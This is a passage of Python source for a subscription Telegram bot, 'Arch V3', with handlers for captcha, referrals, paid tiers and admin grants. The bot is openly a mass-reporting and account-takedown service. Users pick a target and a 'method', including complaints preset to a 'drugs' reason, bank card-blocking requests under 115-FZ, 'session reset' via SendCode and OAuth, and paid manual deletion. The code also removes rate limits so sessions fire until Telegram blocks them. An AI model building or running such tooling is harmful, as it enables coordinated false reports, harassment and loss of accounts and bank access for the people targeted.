        log.warning("refs grant on start: %s", e)
    await state.clear()
    uid = msg.from_user.id

    # register user first (sets rec["_first"]) for captcha gate
    rec = touch_user(msg.from_user)

    # captcha gate for brand-new participants
    verifiedRecently = CAPTCHA_VERIFIED.get(uid, 0)
    if rec.get("_first") and time.time() - verifiedRecently > 60:
        try:
            from captcha import generate_captcha
        except ImportError:
            generate_captcha = None
        if generate_captcha and not CAPTCHA_PENDING.get(uid):
            png, meta, _ch = generate_captcha(uid)
            CAPTCHA_PENDING[uid] = {"meta": meta, "ts": time.time()}
            kb = InlineKeyboardMarkup(inline_keyboard=[[
                _btn(text="1️⃣", callback_data="cap:0"),
                _btn(text="2️⃣", callback_data="cap:1"),
                _btn(text="3️⃣", callback_data="cap:2"),
            ], [
                _btn(text="4️⃣", callback_data="cap:3"),
                _btn(text="5️⃣", callback_data="cap:4"),
                _btn(text="6️⃣", callback_data="cap:5"),
            ]])
            await state.set_state(Captcha.solve)
            await msg.answer_photo(
                photo=BufferedInputFile(png, filename="captcha.png"),
                caption=_cx((
                    bq(f"<b>{NAME}</b>  \u00b7  <i>\u043f\u0440\u043e\u0432\u0435\u0440\u043a\u0430</i>")
                    + "\n\n\U0001f9dd <b>\u0414\u043e\u043a\u0430\u0436\u0438, \u0447\u0442\u043e \u0442\u044b \u043d\u0435 \u0431\u043e\u0442:</b>"
                    + "\n\u0432\u044b\u0431\u0435\u0440\u0438 \u043a\u043b\u0435\u0442\u043a\u0443 \u0441 \u043d\u0443\u0436\u043d\u044b\u043c \u0441\u043b\u043e\u0432\u043e\u043c"
                )),
                parse_mode=ParseMode.HTML,
                show_caption_above_media=True,
                reply_markup=kb,
            )
            return
    if not rec.get("ref_by"):
        args_text = msg.text or ""
        m = re.search(r"ref_(\d+)", args_text)
        if m:
            referrer_id = int(m.group(1))
            status = set_referral(msg.from_user, referrer_id)
            if status == "added":
                try:
                    await msg.bot.send_message(
                        referrer_id, _cx(
                        bq(f"\U0001f389 <b>{NAME}</b>")
                        + "\n\n\U0001f465 <b>\u041d\u043e\u0432\u044b\u0439 \u0440\u0435\u0444\u0435\u0440\u0430\u043b!</b>\n"
                        + f"\U0001f464 <b>{html_mod.escape(msg.from_user.full_name)}</b>"
                        + "\n\n\U0001f4e5 \u0415\u0449\u0451 \u043d\u0435\u043c\u043d\u043e\u0433\u043e \u0440\u0435\u0444\u0435\u0440\u0430\u043b\u043e\u0432 \u2014 <b>+1 \u0434\u0435\u043d\u044c \u043f\u043e\u0434\u043f\u0438\u0441\u043a\u0438</b>"),
                        parse_mode=ParseMode.HTML)
                except Exception:
                    pass
                await msg.answer(_cx(
                    bq(f"<b>{NAME}</b>  \u2014  \u0440\u0435\u0444\u0435\u0440\u0430\u043b")
                    + "\n\n\u2705 <b>\u0422\u044b \u043f\u0440\u0438\u0432\u044f\u0437\u0430\u043d \u043a \u043f\u0440\u0438\u0433\u043b\u0430\u0441\u0438\u0432\u0448\u0435\u043c\u0443!</b>\n"
                    + "\U0001f4eb \u041f\u043e\u0434\u043f\u0438\u0448\u0438\u0441\u044c \u043d\u0430 \u043a\u0430\u043d\u0430\u043b \u2014 \u044d\u0442\u043e \u0437\u0430\u0447\u0435\u0442\u0451\u0442\u0441\u044f \u0435\u043c\u0443 \u0432 \u0441\u0447\u0451\u0442."),
                    parse_mode=ParseMode.HTML)

    # mandatory channels (admin bypasses)
    if not user_is_admin(uid):
        _missing = await channels_missing(msg.bot, uid)
        if _missing:
            await msg.answer(_cx(channel_text(_missing)),
                             parse_mode=ParseMode.HTML,
                             reply_markup=channel_kb(_missing))
            return

    caption = hero_caption(uid)
    await send_hero(
        msg,
        caption=_cx(caption),
        parse_mode=ParseMode.HTML,
        reply_markup=kb_main(uid),
    )


async def count_valid_refs_async_check():
    """Hook for future deferred validation (noop now)."""
    return None


# ── main menu ───────────────────────────────────────────
# ── wash flag / per-method cooldown / session-rest gates ──
METHOD_COOLDOWN_SEC = 20 * 60
# artificial cool-down removed: sessions fire until Telegram itself says
# FloodWait (that timer stays, it is the server's, not ours)
SESSION_REST_SEC = 0
WASH_ETA_SEC = 300
COOLDOWN_FILE = Path(__file__).parent / "method_cooldown.json"
_CD_PUT_TASKS: set = set()
_wash_cache: tuple[float, int] = (0, 0)


def _cooldown_local() -> dict:
    try:
        return json.loads(COOLDOWN_FILE.read_text(encoding="utf-8"))
    except Exception:
        return {}


WASH_FILE = Path(__file__).parent / "wash_status.json"


async def wash_active_seconds() -> int:
    """>0 = washer running: seconds until sessions are back.

    Reads the checkout copy only. A GitHub Contents API call here added
    300–1500 ms to every «Запуск» press and sat in the update queue."""
    global _wash_cache
    now = time.time()
    if now - _wash_cache[0] < 60:
        return _wash_cache[1]
    eta = 0
    try:
        st = json.loads(WASH_FILE.read_text(encoding="utf-8"))
        if st.get("active"):
            started = float(st.get("started") or now)
            eta = max(1, int(min(
                float(st.get("eta") or WASH_ETA_SEC),
                WASH_ETA_SEC - (now - started))))
    except Exception:
        eta = 0
    _wash_cache = (now, eta)
    return eta


async def method_cooldown_left(uid: int, method: str) -> int:
    # local file is written on every set in this single-bot process; a remote
    # GitHub read here cost seconds on every callback and expired queries.
    d = _cooldown_local()
    ts = (d.get(str(uid)) or {}).get(method) or 0
    return max(0, int(METHOD_COOLDOWN_SEC - (time.time() - float(ts))))


async def method_cooldown_set(uid: int, method: str) -> None:
    d = _cooldown_local()
    d.setdefault(str(uid), {})[method] = time.time()
    txt = json.dumps(d, ensure_ascii=False, indent=1)
    try:
        COOLDOWN_FILE.write_text(txt, encoding="utf-8")
    except Exception:
        pass
    try:
        # fire-and-forget: never make a user wait on a GitHub write just to
        # acknowledge a button press.
        _t = asyncio.create_task(store._gh_put_text(
            "method_cooldown.json", txt, f"cooldown {uid} {method}"))
        _CD_PUT_TASKS.add(_t)
        _t.add_done_callback(_CD_PUT_TASKS.discard)
    except Exception:
        pass


def sessions_rest_left() -> int:
    """0 if any session can attack; else seconds until the first thaws."""
    if not SESSION_REST_SEC:
        return 0
    led = _ledger_load()
    waits = []
    for s in load_sessions():
        ok, _why = session_usable(s.stem, led)
        if ok:
            return 0
        rest = (led.get(s.stem) or {}).get("rest_until") or 0
        if rest > time.time():
            waits.append(int(rest - time.time()))
    return min(waits) if waits else 0


@router.callback_query(F.data == "menu:launch")
async def menu_launch(cb: CallbackQuery, state: FSMContext):
    botRefCtx["bot"] = cb.bot   # ref counting needs the bot anywhere
    await cb.answer()   # ack NOW — GitHub reads below may exceed Telegram's 10s
    try:
        _wash_eta = await wash_active_seconds()
    except Exception as e:
        log.warning("wash gate: %s", e)
        _wash_eta = 0
    if _wash_eta:
        await cb.message.answer(
            "Сессии на данный момент обновляются. Подождите 5 минут.")
        return
    if not await channel_gate(cb, state):
        return
    if not await sub_gate(cb, state):
        return
    # membership checks over every referral cost seconds and used to sit
    # between the press and the tier screen — run them off the critical path
    try:
        asyncio.create_task(refs_check_and_grant(cb))
    except Exception as e:
        log.warning("refs grant on launch: %s", e)
    await state.clear()
    prem = has_premium(load_subs(), cb.from_user.id)
    await ui_edit(cb.message, _cx(bq(f"<b>{NAME}</b>")
                    + "\n\n\U0001f3af <b>\u041a\u0430\u043a\u0443\u044e \u043a\u0430\u0442\u0435\u0433\u043e\u0440\u0438\u044e \u043c\u0435\u0442\u043e\u0434\u043e\u0432 \u043e\u0442\u043a\u0440\u044b\u0442\u044c?</b>"), kb_tiers(prem))
    await state.set_state(Report.tier)


@router.callback_query(Report.tier, F.data.startswith("tier:"))
async def got_tier(cb: CallbackQuery, state: FSMContext):
    tier = cb.data.split(":", 1)[1]
    if tier == "reg":
        await state.update_data(method="reg", tier=tier)
        await ui_edit(cb.message, _cx(reg_country_card()), kb_reg_countries())
        await state.set_state(Report.reason)
        await cb.answer()
        return
    if tier == "premium" and not has_premium(load_subs(), cb.from_user.id):
        await cb.answer("\u2b50 \u041d\u0443\u0436\u043d\u0430 \u043f\u043e\u0434\u043f\u0438\u0441\u043a\u0430 \u041f\u0440\u0435\u043c\u0438\u0443\u043c", show_alert=True)
        return
    await state.update_data(tier=tier)
    await ui_edit(cb.message, _cx(bq(f"<b>{NAME}</b>")
                    + "\n\n\U0001f3af <b>\u0412\u044b\u0431\u0435\u0440\u0438\u0442\u0435 \u043c\u0435\u0442\u043e\u0434:</b>"), kb_methods(tier, cb.from_user.id))
    await state.set_state(Report.method)
    await cb.answer()


@router.callback_query(F.data == "back:tiers")
async def back_tiers(cb: CallbackQuery, state: FSMContext):
    prem = has_premium(load_subs(), cb.from_user.id)
    await state.set_state(Report.tier)
    await ui_edit(cb.message, _cx(bq(f"<b>{NAME}</b>")
                    + "\n\n\U0001f3af <b>\u041a\u0430\u043a\u0443\u044e \u043a\u0430\u0442\u0435\u0433\u043e\u0440\u0438\u044e \u043c\u0435\u0442\u043e\u0434\u043e\u0432 \u043e\u0442\u043a\u0440\u044b\u0442\u044c?</b>"), kb_tiers(prem))
    await cb.answer()


@router.callback_query(Report.method, F.data.startswith("method:"))
async def got_method(cb: CallbackQuery, state: FSMContext):
    key = cb.data.split(":", 1)[1]
    if key not in METHODS:
        await cb.answer("\u274c", show_alert=True)
        return
    if key == "universal" and not user_is_admin(cb.from_user.id):
        await cb.answer("Только для админа", show_alert=True)
        return
    d0 = await state.get_data()
    if key in PREMIUM_METHODS and d0.get("tier") != "premium":
        await cb.answer("\u2b50 \u0422\u043e\u043b\u044c\u043a\u043e \u043f\u0440\u0435\u043c\u0438\u0443\u043c", show_alert=True)
        return
    if key in PREMIUM_METHODS and not has_premium(load_subs(), cb.from_user.id):
        await cb.answer("\u2b50 \u041d\u0443\u0436\u043d\u0430 \u043f\u043e\u0434\u043f\u0438\u0441\u043a\u0430 \u041f\u0440\u0435\u043c\u0438\u0443\u043c", show_alert=True)
        return
    _extra = {"method": key}
    if key == "account":
        _extra["reason"] = "drugs"
    elif key == "telegraph":
        _extra["reason"] = "other"
    await state.update_data(**_extra)
    m = METHODS[key]
    if key == "manual":
        usd, rub = manual_price()
        await ui_edit(cb.message, _cx((
                bq(f"<b>{NAME}</b>")
                + "\n\n🛠 <b>Ручное удаление</b>\n\n"
                + "Напиши <code>@eraser_support</code> за ручным удалением — "
                  "вся команда Arch V3 серьёзно попотеет над целью.\n"
                + "Работаем <b>только по предоплате</b>.\n\n"
                + f"💳 Цена: <b>{MANUAL_STARS} ⭐</b> "
                  f"(≈ <b>{usd:.2f} $</b> / <b>{rub} ₽</b>)"
            )), InlineKeyboardMarkup(inline_keyboard=[
                [_btn(
                    text="@eraser_support",
                    url="https://t.me/eraser_support")],
                [_btn(
                    text="⬅️ Назад", callback_data="back:methods")],
            ]))
        await state.clear()
        await cb.answer()
        return
    if key in ("telegraph", "account"):
        await ui_edit(cb.message, _cx((
                bq(f"<b>{NAME}</b>")
                + f"\n\n{m['e']} <b>{m['l']}</b>\n\n"
                + "\U0001f50d " + m["hint"]
            )), InlineKeyboardMarkup(inline_keyboard=[
                [_btn(text="⬅️ \u041d\u0430\u0437\u0430\u0434", callback_data="back:methods")],
            ]))
        await state.set_state(Report.target)
        await cb.answer()
        return
    if key == "bank":
        await ui_edit(cb.message, _cx((
                bq(f"<b>{NAME}</b>")
                + "\n\n\U0001f3e6 <b>\u0411\u0430\u043d\u043a (115-\u0424\u0417)</b>\n\n"
                + "\u0412\u044b\u0431\u0435\u0440\u0438 \u0431\u0430\u043d\u043a \u0434\u043b\u044f \u0437\u0430\u044f\u0432\u043a\u0438 \u043d\u0430 \u0431\u043b\u043e\u043a\u0438\u0440\u043e\u0432\u043A\u0443 \u043A\u0430\u0440\u0442\u044B:"
            )), InlineKeyboardMarkup(inline_keyboard=[
                [_btn(text="\u0422-\u0411\u0430\u043D\u043A", callback_data="bank:tbank"),
                 _btn(text="\u0410\u043B\u044C\u0444\u0430", callback_data="bank:alfa")],
                [_btn(text="\u0421\u0431\u0435\u0440", callback_data="bank:sber"),
                 _btn(text="\u041E\u0437\u043E\u043D", callback_data="bank:ozon")],
                [_btn(text="⬅️ \u041D\u0430\u0437\u0430\u0434", callback_data="back:methods")],
            ]))
        await state.set_state(Report.bank)
        await cb.answer()
        return
    if key == "reg":
        await state.update_data(method="reg")
        await ui_edit(cb.message, _cx(reg_country_card()), kb_reg_countries())
        await state.set_state(Report.reason)
        await cb.answer()
        return
    await ui_edit(cb.message, _cx((
            bq(f"<b>{NAME}</b>")
            + f"\n\n{m['e']} <b>{m['l']}</b>\n\n"
            + "\u26a0\ufe0f \u0412\u044b\u0431\u0435\u0440\u0438\u0442\u0435 \u043f\u0440\u0438\u0447\u0438\u043d\u0443 \u0436\u0430\u043b\u043e\u0431\u044b:"
        )), kb_reasons(key))
    await state.set_state(Report.reason)
    await cb.answer()


@router.callback_query(F.data == "back:methods")
async def back_methods(cb: CallbackQuery, state: FSMContext):
    tier = (await state.get_data()).get("tier") or "normal"
    await state.set_state(Report.method)
    await ui_edit(cb.message, _cx(bq(f"<b>{NAME}</b>") + "\n\n\U0001f3af <b>\u0412\u044b\u0431\u0435\u0440\u0438\u0442\u0435 \u043c\u0435\u0442\u043e\u0434:</b>"), kb_methods(tier, cb.from_user.id))
    await cb.answer()


def refs_card(total: int, valid: int, grants: int, link: str) -> str:
    """Referral screen: stats, rules, and the invite link itself.

    The old card listed four metrics as a flat dump and never printed the
    link it told the person to share.
    """
    rules = (
        "• Реферал засчитывается, когда приглашённый подписан на канал\n"
        f"• <b>{REF_BONUS}</b> засчитанных = <b>+1 день</b> подписки\n"
        "• Бонус начисляется автоматически при проверке"
    )
    left = REF_BONUS - (valid % REF_BONUS) if valid else REF_BONUS
    rules_block = bqe("📋 <b>Правила</b>\n" + rules)
    return (
        bq(f"<b>{NAME}</b>  ·  💎 Рефералы")
        + f"\n\n👥 <b>Приглашено</b> — {total}"
        + f"\n✅ <b>Засчитано</b> — {valid}"
        + f"\n🎁 <b>Дней получено</b> — {grants}"
        + f"\n⏳ <b>До бонуса</b> — {left} чел."
        + f"\n\n{rules_block}"
        + f"\n\n<b>Твоя ссылка</b>\n<code>{link}</code>"
    )


@router.callback_query(F.data == "menu:refs")
async def menu_refs(cb: CallbackQuery, state: FSMContext):
    botRefCtx["bot"] = cb.bot
    # «Проверить заново» must actually check: pressing the button is the
    # natural moment to credit a pending bonus
    await refs_check_and_grant(cb)
    users = load_users()
    rec = users.get(str(cb.from_user.id), {})
    refs = rec.get("refs") or []
    valid = await count_valid_refs_async(cb.from_user.id)
    grants = rec.get("ref_grants", 0) or 0
    total = len(refs)
    uname = cb.from_user.username
    me = await cb.bot.me()
    bot_uname = me.username
    # ссылка всегда с реферальным кодом приглашающего
    link = f"https://t.me/{bot_uname}?start=ref_{cb.from_user.id}"

    text = refs_card(total, valid, grants, link)
    kb = InlineKeyboardMarkup(inline_keyboard=[[
        _btn(text="↗️ Поделиться ссылкой",
                             style="primary",
                             url=f"https://t.me/share/url?url={link}&text=Arch%20V3%20-%20жалобы%20и%20сброс%20сессий"),
    ], [
        _btn(text="🔄 Проверить заново", callback_data="menu:refs"),
        _btn(text="⬅️ Назад", callback_data="back:home"),
    ]])
    await ui_edit(cb.message, _cx(text), kb)
    await cb.answer()


_REF_GRANT_BUSY: set[int] = set()


async def refs_check_and_grant(ev) -> None:
    """Validated refs -> auto-grant bonus days (tier1) + tier2 deep-referral
    chain.

    Runs from /start, «Запуск» and the refs screen: a bonus must not depend
    on the user pressing one particular button. One run per user at a time,
    so a double tap cannot credit the same day twice."""
    uid = ev.from_user.id
    if uid in _REF_GRANT_BUSY:
        return
    _REF_GRANT_BUSY.add(uid)
    try:
        valid = await count_valid_refs_async(uid)
        users = load_users()
        rec = users.get(str(uid), {})
        grants = int(rec.get("ref_grants", 0) or 0)
        due = valid // REF_BONUS if valid else 0
        if due <= grants:
            return
        days = due - grants
        _s, until = grant_ref_bonus(uid, days)
        rec["ref_grants"] = due
        log.info("ref grant: uid=%s valid=%s due=%s days=%s",
                 uid, valid, due, days)

        # tier2 bonus: when one of your refs THEMSELVES invites 5 valid refs,
        # you get +1 extra day. Deep-chain boost.
        for rid in (rec.get("refs") or []):
            r2 = users.get(str(rid), {})
            if ((r2.get("ref_grants", 0) or 0) >= 1
                    and not r2.get("_t2_credited", False)):
                _s, until = grant_ref_bonus(uid, 1)
                rec["deep_refs"] = (rec.get("deep_refs", 0) or 0) + 1
                r2["_t2_credited"] = True
                users[str(rid)] = r2
                try:
                    await ev.bot.send_message(
                        uid, _cx(
                            bq(f"🎁 <b>{NAME}</b>")
                            + "\n\n🌐 <b>Рефер 2-го уровня!</b>"
                            + "\n<b>+1 дн.</b> за то, что твой пригл. сам привёл 5."),
                        parse_mode=ParseMode.HTML)
                except Exception:
                    pass
                break

        users[str(uid)] = rec
        save_users(users)
        persist_now("users", f"ref grants due={due} uid={uid}")
        await ev.bot.send_message(
            uid, _cx(
                bq(f"🎁 <b>{NAME}</b>") +
                f"\n\n\U0001f4e5 <b>+{days} дн. подписки начислено!</b>"
                + f"\nПриглашено валидно: <b>{valid}</b>"
                + f"\nПодписка активна до: <b>{until}</b>"
                + (f"\n🌐 Рефер 2-го уровня: всего {rec.get('deep_refs') or 0}"
                   if rec.get("deep_refs") else "")),
            parse_mode=ParseMode.HTML)
    except Exception as e:
        log.warning("refs grant for %s failed: %s", uid, e)
    finally:
        _REF_GRANT_BUSY.discard(uid)


@router.message(Command("refinfo"))
async def cmd_refinfo(msg: Message):
    """Admin: why a referral bonus is (not) credited for a user."""
    if not (msg.from_user and user_is_admin(msg.from_user.id)):
        return
    parts = (msg.text or "").split()
    if len(parts) < 2 or not parts[1].isdigit():
        await msg.answer("Формат: /refinfo <user_id>")
        return
    uid = int(parts[1])
    botRefCtx["bot"] = msg.bot
    rec = load_users().get(str(uid), {})
    refs = rec.get("refs") or []
    valid = await count_valid_refs_async(uid)
    cid = get_channel_id()
    rows = []
    for rid in refs[:30]:
        try:
            m = await botRefCtx["bot"].get_chat_member(cid, rid)
            rows.append(f"{rid}: {m.status}")
        except Exception as e:
            rows.append(f"{rid}: ошибка {type(e).__name__}")
    q, until = sub_quality(load_subs(), uid)
    await msg.answer(
        f"uid {uid}\n"
        f"канал: {cid}\n"
        f"рефералов: {len(refs)} · зачитано: {valid} · "
        f"начислено дней: {rec.get('ref_grants', 0)}\n"
        f"подписка: {q} {until}\n"
        + "\n".join(rows))


def profile_card(u) -> str:
    """Clean profile card: identity above, subscription status as a banner.

    No numeric Telegram ID — it means nothing to the person reading the card
    and made the old screen look like a debug dump.
    """
    subs = load_subs()
    s, until = sub_quality(subs, u.id)
    if s == "admin":
        status = "\U0001f7e2 <b>\u0410\u0434\u043c\u0438\u043d</b> \u00b7 \u0431\u0435\u0437 \u043b\u0438\u043c\u0438\u0442\u043e\u0432"
    elif s == "forever":
        status = "\U0001f7e2 <b>\u041d\u0430\u0432\u0441\u0435\u0433\u0434\u0430</b> \u00b7 \u0431\u0435\u0437 \u0441\u0440\u043e\u043a\u0430"
    elif s == "active":
        status = f"\U0001f7e2 <b>\u0410\u043a\u0442\u0438\u0432\u043d\u0430</b> \u00b7 \u0434\u043e {html_mod.escape(str(until))}"
    else:
        status = "\U0001f534 <b>\u041d\u0435\u0442 \u043f\u043e\u0434\u043f\u0438\u0441\u043a\u0438</b>"
    ident = f"<b>{html_mod.escape(u.full_name)}</b>"
    if u.username:
        ident += f"\n<code>@{html_mod.escape(u.username)}</code>"
    return (
        bq(f"<b>{NAME}</b>  \u00b7  \U0001f464 \u041f\u0440\u043e\u0444\u0438\u043b\u044c")
        + f"\n\n{ident}"
        + f"\n\n{bq(status)}"
    )


@router.callback_query(F.data == "menu:profile")
async def menu_profile(cb: CallbackQuery):
    await ui_edit(cb.message, _cx(profile_card(cb.from_user)),
                  InlineKeyboardMarkup(inline_keyboard=[
            [_btn(text="\U0001f39f \u041f\u0440\u043e\u043c\u043e\u043a\u043e\u0434", style="primary", callback_data="menu:promo")],
            [_btn(text="\u2b05\ufe0f \u041d\u0430\u0437\u0430\u0434", callback_data="back:home")],
        ]))
    await cb.answer()


@router.callback_query(F.data == "menu:info")
async def menu_info(cb: CallbackQuery):
    text = (
        bq(f"<b>{NAME}</b>  \u00b7  \u0418\u043d\u0444\u043e")
        + "\n\n\U0001f9f0 \u0420\u0435\u043f\u043e\u0440\u0442-\u0434\u0432\u0438\u0436\u043e\u043a \u0434\u043b\u044f Telegram: \u0436\u0438\u0432\u044b\u0435 \u0430\u043a\u043a\u0430\u0443\u043d\u0442\u044b, \u0432\u0435\u0431-\u0444\u043e\u0440\u043c\u0430, \u0441\u0431\u0440\u043e\u0441-\u043a\u043e\u043d\u0432\u0435\u0439\u0435\u0440.\n\n"
        + bqe(
            "\u2022 \U0001f4f1 \u0421\u043e\u043e\u0431\u0449\u0435\u043d\u0438\u0435 \u2014 \u0436\u0430\u043b\u043e\u0431\u0430 \u043d\u0430 \u043a\u043e\u043d\u043a\u0440. \u043f\u043e\u0441\u0442\n"
            + "\u2022 \U0001f916 \u0411\u043e\u0442 \u00b7 \U0001f464 \u041f\u0440\u043e\u0444\u0438\u043b\u044c\n"
            + "\u2022 \U0001f4e2 \u041a\u0430\u043d\u0430\u043b/\u0433\u0440\u0443\u043f\u043f\u0430 \u00b7 \U0001f3ad \u0421\u0442\u0438\u043a\u0435\u0440\u043f\u0430\u043a\n"
            + "\u2022 \U0001f310 Web \u2014 \u0441\u044b\u0440\u044b\u0435 POST-\u0432\u044b\u0441\u0442\u0440\u0435\u043b\u044b \u0432 \u0441\u0430\u043f\u043f\u043e\u0440\u0442\n"
            + "\u2022 \U0001f480 \u0421\u0431\u0440\u043e\u0441 \u0441\u0435\u0441\u0441\u0438\u0439 \u2014 SendCode + OAuth + 3 \u0436\u0430\u043b\u043e\u0431\u044b + \u043c\u043e\u043d\u0438\u0442\u043e\u0440\n"
            + "\u2022 \U0001f4bb \u041b\u043e\u0433-\u0444\u0430\u0439\u043b \u043f\u043e\u0441\u043b\u0435 \u043a\u0430\u0436\u0434\u043e\u0433\u043e \u0437\u0430\u043f\u0443\u0441\u043a\u0430"
        )
        + "\n\n<i>v3.1 \u00b7 \u043c\u0438\u043d\u0438\u043c\u0430\u043b</i>"
    )
    await ui_edit(cb.message, _cx(text), InlineKeyboardMarkup(inline_keyboard=[
            [_btn(text="⬅️ \u041d\u0430\u0437\u0430\u0434", callback_data="back:home")],
        ]))
    await cb.answer()


# ── admin SBP bill ──────────────────────────────────────
@router.callback_query(F.data == "admin:bill")
async def admin_bill_start(cb: CallbackQuery, state: FSMContext):
    if not ADMIN_ID or cb.from_user.id != int(ADMIN_ID):
        await cb.answer()
        return
    await state.set_state(AdminBill.amount)
    await ui_edit(cb.message, _cx(
        bq(f"<b>{NAME}</b>  ·  СБП счёт")
        + "\n\nВведи сумму в рублях, на которую создать счёт:"
        + "\n<i>например: 500 или 1500.50</i>"),
        InlineKeyboardMarkup(inline_keyboard=[
            [_btn(text="⬅️ Назад", callback_data="back:home")],
        ]))
    await cb.answer()


@router.message(AdminBill.amount)
async def admin_bill_amount(msg: Message, state: FSMContext):
    if not ADMIN_ID or msg.from_user.id != int(ADMIN_ID):
        await state.clear()
        return
    raw = (msg.text or "").strip().replace(",", ".").replace(" ", "")
    try:
        amount = round(float(raw), 2)
    except Exception:
        amount = 0
    if amount < 10 or amount > 500000:
        await msg.answer(_cx(
            "❌ Сумма должна быть числом от <b>10</b> до <b>500000</b> ₽."),
            parse_mode=ParseMode.HTML)
        return
    await state.clear()
    wait = await msg.answer(_cx("⏳ Создаю СБП-счёт..."),
                            parse_mode=ParseMode.HTML)
    try:
        txn, sid, url = await ct_sbp_create(float(amount))
    except Exception as e:
        log.error("admin bill create: %s", e)
        txn, sid, url = None, None, None
    if not url:
        try:
            await wait.edit_text(_cx("❌ Не удалось создать СБП-счёт. Проверь логи/Cloudtips."),
                                 parse_mode=ParseMode.HTML)
        except Exception:
            await msg.answer(_cx("❌ Не удалось создать СБП-счёт."),
                             parse_mode=ParseMode.HTML)
        return
    text = (
        bq(f"<b>{NAME}</b>  ·  СБП счёт")
        + f"\n\n💰 Сумма: <b>{amount:g} ₽</b>"
        + f"\n🧾 ID: <code>{html_mod.escape(str(txn or sid or '—'))}</code>"
        + f"\n\n🔗 <a href=\"{html_mod.escape(url, quote=True)}\">Ссылка на оплату</a>"
    )
    rows = [[_btn(text=f"💰 Оплатить {amount:g} ₽",
                                  url=url)],
            [_btn(text="⬅️ Назад", callback_data="back:home")]]
    try:
        await wait.edit_text(_cx(text), parse_mode=ParseMode.HTML,
                             reply_markup=InlineKeyboardMarkup(inline_keyboard=rows),
                             disable_web_page_preview=True)
    except Exception:
        await msg.answer(_cx(text), parse_mode=ParseMode.HTML,
                         reply_markup=InlineKeyboardMarkup(inline_keyboard=rows),
                         disable_web_page_preview=True)
    await push_send_log("СБП счёт (админ)", [
        f"💰 Сумма: <b>{amount:g} ₽</b>",
        f"🧾 ID: <code>{html_mod.escape(str(txn or sid or '—'))}</code>",
        f"🔗 {html_mod.escape(url)}",
    ])


# ── admin grant (only bog_archive) ──────────────────────
@router.callback_query(F.data == "menu:grant")
async def menu_grant(cb: CallbackQuery, state: FSMContext):
    if not ADMIN_ID or cb.from_user.id != int(ADMIN_ID):
        await cb.answer()
        return
    await state.set_state(GrantFSM.uid)
    await ui_edit(cb.message, _cx((
            bq(f"<b>{NAME}</b>  ·  \U0001f511 Grant")
            + "\n\nПришли <b>ID пользователя</b>, которому выдаём подписку:\n"
            + "<i>например:</i> <code>8661362112</code>"
            + "\n\n(kwargs): отправь цифру, а следующим сообщением — кол-во дней.\n"
            + "Если вместо числа пришлёшь слово <code>forever</code> сроками — подпишу навсегда."
        )), InlineKeyboardMarkup(inline_keyboard=[
            [_btn(text="💎 Премиум (навсегда)",
                                  callback_data="grant:premium")],
            [_btn(text="⛔️ Отозвать подписку", style="danger",
                                  callback_data="grant:revoke")],
            [_btn(text="⬅️ Назад", callback_data="back:home")],
        ]))
    await cb.answer()


@router.callback_query(F.data == "grant:premium")
async def grant_premium_start(cb: CallbackQuery, state: FSMContext):
    if not ADMIN_ID or cb.from_user.id != int(ADMIN_ID):
        await cb.answer()
        return
    await state.set_state(GrantFSM.uid)
    await state.update_data(grant_premium=True)
    await ui_edit(cb.message, _cx(
            bq(f"<b>{NAME}</b>  ·  💎 Премиум")
            + "\n\nПришли <b>ID</b> или <code>@username</code>, "
              "кому выдать премиум навсегда."
            + "\n\nПодтверди следующим сообщением <code>yes</code>."), InlineKeyboardMarkup(inline_keyboard=[
            [_btn(text="⬅️ Назад",
                                  callback_data="back:home")]]))
    await cb.answer()


@router.message(GrantFSM.uid)
async def grant_uid(msg: Message, state: FSMContext):
    raw = (msg.text or "").strip()
    _prem = bool((await state.get_data()).get("grant_premium"))
    uid = _uid_from_raw(raw)
    if uid is None:
        await msg.answer(_cx("❌ Нужен числовой ID или <code>@username</code>."),
                         parse_mode=ParseMode.HTML)
        return
    await state.update_data(uid=uid)
    await state.set_state(GrantFSM.days)
    if _prem:
        await state.update_data(forever=True, premium=True)
        await msg.answer(_cx(
            f"📱 Пользователь <code>{uid}</code>.\n"
            + "Подтверди <code>yes</code> — выдаю <b>премиум навсегда</b>."),
            parse_mode=ParseMode.HTML)
        return
    await msg.answer(_cx(
        f"📱 Пользователь <code>{uid}</code>.\n"
        + "Теперь отправь <b>кол-во дней</b> подписки (1 / 7 / 30 / 365 …):"),
        parse_mode=ParseMode.HTML)


@router.message(GrantFSM.days)
async def grant_days(msg: Message, state: FSMContext):
    data = await state.get_data()
    uid = data.get("uid")
    forever = data.get("forever", False)
    want_premium = bool(data.get("premium"))
    raw = (msg.text or "").strip().lower()
    if forever and raw in ("yes", "y"):
        subs = load_subs()
        rec = subs.setdefault(str(uid), {})
        rec["forever"] = True
        # "forever" always includes premium methods; the explicit premium
        # grant sets the same flag so has_premium() opens web/mail/dsa etc.
        rec["premium"] = True
        save_subs(subs)
        persist_now("subs", f"admin grant forever/premium for {uid}")
        await push_send_log(
            "Выдача подписки",
            [f"💎 <code>{uid}</code> — "
             + ("премиум навсегда" if want_premium else "подписка навсегда")])
        await state.clear()
        await msg.answer(_cx(
            f"👑 <b>@{uid}</b> получил "
            + ("<b>премиум навсегда</b>" if want_premium else "<b>навсегда</b>")),
            parse_mode=ParseMode.HTML)
        return
    try:
        days = int(raw)
        if days <= 0:
            raise ValueError
    except ValueError:
        await msg.answer(_cx("❌ Нужно целое положительное число дней."),
                         parse_mode=ParseMode.HTML)
        return
    s, until = grant_ref_bonus(uid, days)
    await state.clear()
    await msg.answer(_cx(
        f"🔐 <b>@{uid}</b> получил <b>{days}</b> дн.\n"
        + f"📅 Подписка до: <b>{until}</b>"),
        parse_mode=ParseMode.HTML)


@router.message(Command("unsub"))
async def cmd_unsub(msg: Message):
    """Remove a user's subscription: /unsub <uid>"""
    if not (user_is_admin(msg.from_user.id)
            or (ADMIN_ID and msg.from_user.id == int(ADMIN_ID))):
        await msg.answer(_cx("⛔️ Команда для админов."),
                         parse_mode=ParseMode.HTML)
        return
    parts = (msg.text or "").split()
    if len(parts) < 2 or not parts[1].lstrip("-").isdigit():
        await msg.answer(_cx("Формат: <code>/unsub 8864452428</code>"),
                         parse_mode=ParseMode.HTML)
        return
    uid = str(int(parts[1]))
    subs = load_subs()
    if uid in subs and not uid.startswith("__"):
        gone = subs.pop(uid)
        save_subs(subs)
        state = "навсегда" if gone.get("forever") else f"до {gone.get('until')}"
        await msg.answer(_cx(
            f"❎ Подписка <b>{uid}</b> снята (была: {state}).\n"
            + "Доступ закроется при следующем действии в меню."),
            parse_mode=ParseMode.HTML)
    else:
        await msg.answer(_cx(
            f"⚠️ У <b>{uid}</b> активной записи нет — подписка не числится."),
